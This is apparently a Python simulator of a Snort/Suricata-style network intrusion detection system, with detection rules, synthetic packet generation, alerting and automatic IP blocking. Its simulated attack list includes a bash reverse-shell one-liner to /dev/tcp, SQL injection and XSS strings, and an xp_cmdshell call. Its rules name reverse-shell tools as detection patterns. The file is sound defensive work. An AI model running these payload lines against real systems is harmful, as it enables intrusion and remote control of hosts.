#!/usr/bin/env python3
"""
Network Intrusion Detection System (NIDS) Engine
Simulates Snort/Suricata-style packet inspection with custom rules.
"""

import json
import time
import random
import hashlib
import logging
import threading
from datetime import datetime
from collections import defaultdict
from dataclasses import dataclass, asdict, field
from typing import Optional
import os

# ─── Logging Setup ───────────────────────────────────────────────────────────
os.makedirs("logs", exist_ok=True)
os.makedirs("alerts", exist_ok=True)
os.makedirs("reports", exist_ok=True)

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.FileHandler("logs/nids.log"),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger("NIDS")


# ─── Data Models ─────────────────────────────────────────────────────────────
@dataclass
class Packet:
    src_ip: str
    dst_ip: str
    src_port: int
    dst_port: int
    protocol: str       # TCP / UDP / ICMP
    payload: str
    flags: list         # SYN, ACK, FIN, RST, PSH, URG
    length: int
    timestamp: float = field(default_factory=time.time)
    packet_id: str = ""

    def __post_init__(self):
        if not self.packet_id:
            raw = f"{self.src_ip}{self.dst_ip}{self.timestamp}{random.random()}"
            self.packet_id = hashlib.md5(raw.encode()).hexdigest()[:12]


@dataclass
class Alert:
    rule_id: str
    severity: str       # CRITICAL / HIGH / MEDIUM / LOW / INFO
    category: str
    message: str
    src_ip: str
    dst_ip: str
    src_port: int
    dst_port: int
    protocol: str
    packet_id: str
    timestamp: str = field(default_factory=lambda: datetime.now().isoformat())
    action_taken: str = "LOGGED"
    raw_payload: str = ""


# ─── Rule Engine ─────────────────────────────────────────────────────────────
class RuleEngine:
    """Loads and evaluates detection rules against packets."""

    def __init__(self, rules_file: str = "rules/custom.rules"):
        self.rules = []
        self.rules_file = rules_file
        self._load_rules()

    def _load_rules(self):
        """Load rules from JSON file."""
        try:
            with open(self.rules_file) as f:
                data = json.load(f)
                self.rules = data.get("rules", [])
            logger.info(f"Loaded {len(self.rules)} detection rules from {self.rules_file}")
        except FileNotFoundError:
            logger.warning(f"Rules file {self.rules_file} not found — using built-in rules.")
            self.rules = self._builtin_rules()

    def _builtin_rules(self) -> list:
        return [
            {
                "id": "1001", "name": "TCP SYN Flood", "severity": "HIGH",
                "category": "DoS", "protocol": "TCP",
                "flags_required": ["SYN"], "flags_forbidden": ["ACK"],
                "dst_ports": [], "src_ports": [],
                "payload_patterns": [], "threshold": None,
                "message": "Possible SYN flood — SYN packet without ACK"
            },
            {
                "id": "1002", "name": "Port Scan Detection", "severity": "MEDIUM",
                "category": "Reconnaissance", "protocol": "TCP",
                "flags_required": ["SYN"], "flags_forbidden": [],
                "dst_ports": [21, 22, 23, 25, 80, 443, 3306, 3389, 8080],
                "src_ports": [], "payload_patterns": [], "threshold": None,
                "message": "Port scan detected on well-known service port"
            },
            {
                "id": "1003", "name": "SSH Brute Force Attempt", "severity": "HIGH",
                "category": "Brute Force", "protocol": "TCP",
                "flags_required": [], "flags_forbidden": [],
                "dst_ports": [22], "src_ports": [],
                "payload_patterns": ["SSH", "login", "password", "auth"],
                "threshold": None,
                "message": "SSH brute-force attempt detected"
            },
            {
                "id": "1004", "name": "SQL Injection Attempt", "severity": "CRITICAL",
                "category": "Web Attack", "protocol": "TCP",
                "flags_required": [], "flags_forbidden": [],
                "dst_ports": [80, 443, 8080, 8443],
                "src_ports": [],
                "payload_patterns": ["UNION SELECT", "OR 1=1", "DROP TABLE",
                                     "'; --", "xp_cmdshell", "EXEC("],
                "threshold": None,
                "message": "SQL injection payload detected in HTTP traffic"
            },
            {
                "id": "1005", "name": "XSS Attack", "severity": "HIGH",
                "category": "Web Attack", "protocol": "TCP",
                "flags_required": [], "flags_forbidden": [],
                "dst_ports": [80, 443, 8080],
                "src_ports": [],
                "payload_patterns": ["<script>", "javascript:", "onerror=", "onload=", "alert("],
                "threshold": None,
                "message": "Cross-Site Scripting (XSS) payload detected"
            },
            {
                "id": "1006", "name": "ICMP Ping Sweep", "severity": "LOW",
                "category": "Reconnaissance", "protocol": "ICMP",
                "flags_required": [], "flags_forbidden": [],
                "dst_ports": [], "src_ports": [],
                "payload_patterns": ["ECHO"], "threshold": None,
                "message": "ICMP ping sweep / network discovery activity"
            },
            {
                "id": "1007", "name": "DNS Exfiltration Attempt", "severity": "HIGH",
                "category": "Data Exfiltration", "protocol": "UDP",
                "flags_required": [], "flags_forbidden": [],
                "dst_ports": [53], "src_ports": [],
                "payload_patterns": ["TXT", "base64", "encoded"],
                "threshold": None,
                "message": "Suspicious DNS query — possible DNS tunnelling / data exfiltration"
            },
            {
                "id": "1008", "name": "FTP Anonymous Login", "severity": "MEDIUM",
                "category": "Authentication", "protocol": "TCP",
                "flags_required": [], "flags_forbidden": [],
                "dst_ports": [21], "src_ports": [],
                "payload_patterns": ["anonymous", "USER anonymous", "PASS"],
                "threshold": None,
                "message": "Anonymous FTP login attempt detected"
            },
            {
                "id": "1009", "name": "Telnet Access Attempt", "severity": "HIGH",
                "category": "Insecure Protocol", "protocol": "TCP",
                "flags_required": [], "flags_forbidden": [],
                "dst_ports": [23], "src_ports": [],
                "payload_patterns": [], "threshold": None,
                "message": "Telnet connection attempt — plaintext protocol"
            },
            {
                "id": "1010", "name": "Reverse Shell Pattern", "severity": "CRITICAL",
                "category": "Malware / C2", "protocol": "TCP",
                "flags_required": [], "flags_forbidden": [],
                "dst_ports": [4444, 5555, 6666, 7777, 8888, 9999, 1337, 31337],
                "src_ports": [],
                "payload_patterns": ["bash -i", "/bin/sh", "nc -e", "python -c", "cmd.exe"],
                "threshold": None,
                "message": "Reverse shell / command execution payload detected"
            },
            {
                "id": "1011", "name": "RDP Brute Force", "severity": "HIGH",
                "category": "Brute Force", "protocol": "TCP",
                "flags_required": [], "flags_forbidden": [],
                "dst_ports": [3389], "src_ports": [],
                "payload_patterns": ["NTLMSSP", "RDP", "login"],
                "threshold": None,
                "message": "RDP brute-force / credential stuffing attempt"
            },
            {
                "id": "1012", "name": "SMTP Spam / Relay", "severity": "MEDIUM",
                "category": "Email Abuse", "protocol": "TCP",
                "flags_required": [], "flags_forbidden": [],
                "dst_ports": [25, 587], "src_ports": [],
                "payload_patterns": ["RCPT TO", "MAIL FROM", "DATA", "HELO", "EHLO"],
                "threshold": None,
                "message": "Suspicious SMTP activity — possible spam relay"
            },
        ]

    def match(self, packet: Packet) -> Optional[dict]:
        """Return the first matching rule or None."""
        payload_upper = packet.payload.upper()

        for rule in self.rules:
            # Protocol check
            if rule["protocol"] not in ("ANY", packet.protocol):
                continue

            # Required flags
            if rule["flags_required"]:
                if not all(f in packet.flags for f in rule["flags_required"]):
                    continue

            # Forbidden flags
            if rule["flags_forbidden"]:
                if any(f in packet.flags for f in rule["flags_forbidden"]):
                    continue

            # Destination port check
            if rule["dst_ports"] and packet.dst_port not in rule["dst_ports"]:
                continue

            # Source port check
            if rule.get("src_ports") and packet.src_port not in rule["src_ports"]:
                continue

            # Payload pattern check (any match triggers)
            if rule["payload_patterns"]:
                if not any(p.upper() in payload_upper for p in rule["payload_patterns"]):
                    continue

            return rule  # First match wins

        return None


# ─── Packet Simulator ────────────────────────────────────────────────────────
class PacketSimulator:
    """Generates a realistic mix of benign and malicious packets."""

    BENIGN_IPS = [f"192.168.1.{i}" for i in range(10, 50)]
    ATTACK_IPS = ["10.0.0.99", "172.16.0.200", "45.33.32.156",
                  "198.51.100.77", "203.0.113.42", "185.220.101.5"]
    SERVER_IPS = ["192.168.1.1", "192.168.1.100", "10.0.0.1"]

    BENIGN_SCENARIOS = [
        ("TCP", 443,  ["SYN", "ACK"], "GET / HTTP/1.1 Host: example.com"),
        ("TCP", 80,   ["SYN", "ACK"], "GET /index.html HTTP/1.1"),
        ("UDP", 53,   [],             "DNS QUERY A www.google.com"),
        ("TCP", 22,   ["SYN", "ACK"], "SSH-2.0-OpenSSH_8.9"),
        ("ICMP", 0,   [],             "ECHO REQUEST"),
        ("TCP", 443,  ["ACK"],        "TLS ClientHello"),
        ("UDP", 123,  [],             "NTP request"),
        ("TCP", 25,   ["SYN"],        "SMTP EHLO mailserver.local"),
    ]

    ATTACK_SCENARIOS = [
        ("TCP", 22,   ["SYN"],        "SSH login password auth attempt root"),
        ("TCP", 80,   ["SYN", "ACK"], "GET /search?q=UNION SELECT * FROM users-- HTTP/1.1"),
        ("TCP", 443,  ["SYN", "ACK"], "POST /login <script>alert('XSS')</script>"),
        ("TCP", 23,   ["SYN"],        "Telnet connection"),
        ("TCP", 21,   ["SYN", "ACK"], "USER anonymous PASS guest@"),
        ("ICMP", 0,   [],             "ECHO REQUEST sweep"),
        ("UDP", 53,   [],             "DNS TXT base64 encoded exfiltration"),
        ("TCP", 4444, ["SYN", "ACK"], "bash -i >& /dev/tcp/10.0.0.99/4444 0>&1"),
        ("TCP", 3389, ["SYN"],        "RDP NTLMSSP login attempt"),
        ("TCP", 80,   ["SYN"],        "GET / HTTP/1.1 SYN SYN SYN"),  # SYN flood
        ("TCP", 3306, ["SYN"],        "MySQL connection attempt"),
        ("TCP", 8080, ["SYN", "ACK"], "POST /api xp_cmdshell('dir c:\\')"),
    ]

    def generate(self, attack_ratio: float = 0.3) -> Packet:
        is_attack = random.random() < attack_ratio
        src_ip = random.choice(self.ATTACK_IPS if is_attack else self.BENIGN_IPS)
        dst_ip = random.choice(self.SERVER_IPS)

        scenarios = self.ATTACK_SCENARIOS if is_attack else self.BENIGN_SCENARIOS
        proto, dport, flags, payload = random.choice(scenarios)

        return Packet(
            src_ip=src_ip,
            dst_ip=dst_ip,
            src_port=random.randint(1024, 65535),
            dst_port=dport,
            protocol=proto,
            payload=payload,
            flags=flags,
            length=random.randint(40, 1500),
        )


# ─── Alert Manager ───────────────────────────────────────────────────────────
class AlertManager:
    """Handles alert persistence, deduplication, and summary stats."""

    def __init__(self, alert_file: str = "alerts/alerts.jsonl"):
        self.alert_file = alert_file
        self.alert_counts: dict[str, int] = defaultdict(int)
        self.ip_threat_score: dict[str, int] = defaultdict(int)
        self.total_alerts = 0
        self._lock = threading.Lock()

    def record(self, alert: Alert):
        with self._lock:
            self.total_alerts += 1
            self.alert_counts[alert.category] += 1
            weight = {"CRITICAL": 10, "HIGH": 5, "MEDIUM": 3, "LOW": 1, "INFO": 0}.get(alert.severity, 1)
            self.ip_threat_score[alert.src_ip] += weight

            with open(self.alert_file, "a") as f:
                f.write(json.dumps(asdict(alert)) + "\n")

    def top_threats(self, n: int = 5) -> list:
        return sorted(self.ip_threat_score.items(), key=lambda x: x[1], reverse=True)[:n]

    def summary(self) -> dict:
        return {
            "total_alerts": self.total_alerts,
            "by_category": dict(self.alert_counts),
            "top_threat_ips": self.top_threats(),
        }


# ─── Response Engine ─────────────────────────────────────────────────────────
class ResponseEngine:
    """Automated response actions for detected intrusions."""

    BLOCK_THRESHOLD = 20       # threat score to auto-block
    QUARANTINE_THRESHOLD = 50  # threat score to quarantine

    def __init__(self):
        self.blocked_ips: set = set()
        self.quarantined_ips: set = set()
        self.block_log: list = []

    def evaluate(self, alert: Alert, threat_score: int) -> str:
        """Decide and execute a response. Returns action string."""
        src = alert.src_ip

        if src in self.quarantined_ips:
            return "QUARANTINED (existing)"

        if src in self.blocked_ips:
            return "BLOCKED (existing)"

        action = "LOGGED"

        # Immediate block on CRITICAL alerts
        if alert.severity == "CRITICAL":
            action = self._block_ip(src, reason=f"CRITICAL alert: {alert.message}")

        # Score-based escalation
        elif threat_score >= self.QUARANTINE_THRESHOLD:
            action = self._quarantine_ip(src, reason=f"Threat score {threat_score}")

        elif threat_score >= self.BLOCK_THRESHOLD:
            action = self._block_ip(src, reason=f"Threat score {threat_score}")

        elif alert.severity == "HIGH":
            action = "RATE_LIMITED"

        return action

    def _block_ip(self, ip: str, reason: str) -> str:
        self.blocked_ips.add(ip)
        entry = {
            "ip": ip, "action": "BLOCKED",
            "reason": reason,
            "timestamp": datetime.now().isoformat()
        }
        self.block_log.append(entry)
        logger.warning(f"[RESPONSE] BLOCKED {ip} — {reason}")
        return f"BLOCKED"

    def _quarantine_ip(self, ip: str, reason: str) -> str:
        self.quarantined_ips.add(ip)
        self.blocked_ips.add(ip)
        entry = {
            "ip": ip, "action": "QUARANTINED",
            "reason": reason,
            "timestamp": datetime.now().isoformat()
        }
        self.block_log.append(entry)
        logger.critical(f"[RESPONSE] QUARANTINED {ip} — {reason}")
        return "QUARANTINED"

    def save_block_log(self, path: str = "logs/response_actions.json"):
        with open(path, "w") as f:
            json.dump({
                "blocked_ips": list(self.blocked_ips),
                "quarantined_ips": list(self.quarantined_ips),
                "actions": self.block_log,
            }, f, indent=2)


# ─── NIDS Core ───────────────────────────────────────────────────────────────
class NIDS:
    def __init__(self, rules_file: str = "rules/custom.rules"):
        self.rule_engine = RuleEngine(rules_file)
        self.alert_manager = AlertManager()
        self.response_engine = ResponseEngine()
        self.simulator = PacketSimulator()

        self.stats = {
            "packets_inspected": 0,
            "packets_clean": 0,
            "packets_malicious": 0,
            "start_time": datetime.now().isoformat(),
        }
        self._running = False

    def start_session(self):
        """Clear stored session data and reset in-memory state for a fresh run."""
        os.makedirs("alerts", exist_ok=True)
        os.makedirs("reports", exist_ok=True)
        os.makedirs("logs", exist_ok=True)

        for path in ("alerts/alerts.jsonl", "logs/response_actions.json"):
            open(path, "w").close()

        self.alert_manager.alert_counts.clear()
        self.alert_manager.ip_threat_score.clear()
        self.alert_manager.total_alerts = 0

        self.response_engine.blocked_ips.clear()
        self.response_engine.quarantined_ips.clear()
        self.response_engine.block_log.clear()

        self.stats = {
            "packets_inspected": 0,
            "packets_clean": 0,
            "packets_malicious": 0,
            "start_time": datetime.now().isoformat(),
        }

        logger.info("New session started — previous alerts and response state cleared")

    def inspect(self, packet: Packet) -> Optional[Alert]:
        """Inspect a single packet. Returns Alert if malicious, else None."""
        self.stats["packets_inspected"] += 1

        # Drop packets from already-blocked IPs silently
        if packet.src_ip in self.response_engine.blocked_ips:
            return None

        matched_rule = self.rule_engine.match(packet)

        if not matched_rule:
            self.stats["packets_clean"] += 1
            return None

        self.stats["packets_malicious"] += 1

        alert = Alert(
            rule_id=matched_rule["id"],
            severity=matched_rule["severity"],
            category=matched_rule["category"],
            message=matched_rule["message"],
            src_ip=packet.src_ip,
            dst_ip=packet.dst_ip,
            src_port=packet.src_port,
            dst_port=packet.dst_port,
            protocol=packet.protocol,
            packet_id=packet.packet_id,
            raw_payload=packet.payload[:120],
        )

        self.alert_manager.record(alert)
        threat_score = self.alert_manager.ip_threat_score[packet.src_ip]
        alert.action_taken = self.response_engine.evaluate(alert, threat_score)

        return alert

    def run_simulation(self, num_packets: int = 500, attack_ratio: float = 0.30):
        """Run a full simulation of network traffic."""
        self.start_session()
        logger.info(f"Starting NIDS simulation — {num_packets} packets, {attack_ratio*100:.0f}% attack ratio")
        self._running = True

        for i in range(num_packets):
            if not self._running:
                break

            packet = self.simulator.generate(attack_ratio)
            alert = self.inspect(packet)

            if alert:
                sev_icon = {"CRITICAL": "🔴", "HIGH": "🟠", "MEDIUM": "🟡",
                            "LOW": "🔵", "INFO": "⚪"}.get(alert.severity, "⚠️")
                logger.warning(
                    f"{sev_icon} [{alert.severity}] {alert.category} | "
                    f"{alert.src_ip}:{alert.src_port} → {alert.dst_ip}:{alert.dst_port} | "
                    f"{alert.message} | Action: {alert.action_taken}"
                )

            # Simulate real-time pacing
            time.sleep(random.uniform(0.01, 0.05))

        self._running = False
        self._finalize()

    def _finalize(self):
        """Save reports after simulation ends."""
        self.response_engine.save_block_log()

        summary = {
            **self.stats,
            "end_time": datetime.now().isoformat(),
            "alert_summary": self.alert_manager.summary(),
            "blocked_ips": list(self.response_engine.blocked_ips),
            "quarantined_ips": list(self.response_engine.quarantined_ips),
        }

        with open("reports/session_report.json", "w") as f:
            json.dump(summary, f, indent=2)

        logger.info("=" * 60)
        logger.info("NIDS SESSION COMPLETE")
        logger.info(f"  Packets inspected : {self.stats['packets_inspected']}")
        logger.info(f"  Clean packets     : {self.stats['packets_clean']}")
        logger.info(f"  Malicious packets : {self.stats['packets_malicious']}")
        logger.info(f"  Total alerts      : {self.alert_manager.total_alerts}")
        logger.info(f"  Blocked IPs       : {len(self.response_engine.blocked_ips)}")
        logger.info(f"  Quarantined IPs   : {len(self.response_engine.quarantined_ips)}")
        logger.info("  Top Threat IPs:")
        for ip, score in self.alert_manager.top_threats():
            logger.info(f"    {ip} — score {score}")
        logger.info("=" * 60)
        logger.info("Reports saved to reports/session_report.json")

        try:
            from generate_report import main as generate_report
            generate_report()
        except Exception as e:
            logger.warning(f"Could not auto-generate HTML report: {e}")


# ─── Entry Point ─────────────────────────────────────────────────────────────
if __name__ == "__main__":
    import sys
    packets = int(sys.argv[1]) if len(sys.argv) > 1 else 300
    ratio   = float(sys.argv[2]) if len(sys.argv) > 2 else 0.30

    os.makedirs("rules", exist_ok=True)
    if not os.path.exists("rules/custom.rules") and os.path.exists("custom.rules"):
        import shutil
        shutil.copy("custom.rules", "rules/custom.rules")

    nids = NIDS(rules_file="rules/custom.rules")
    nids.run_simulation(num_packets=packets, attack_ratio=ratio)
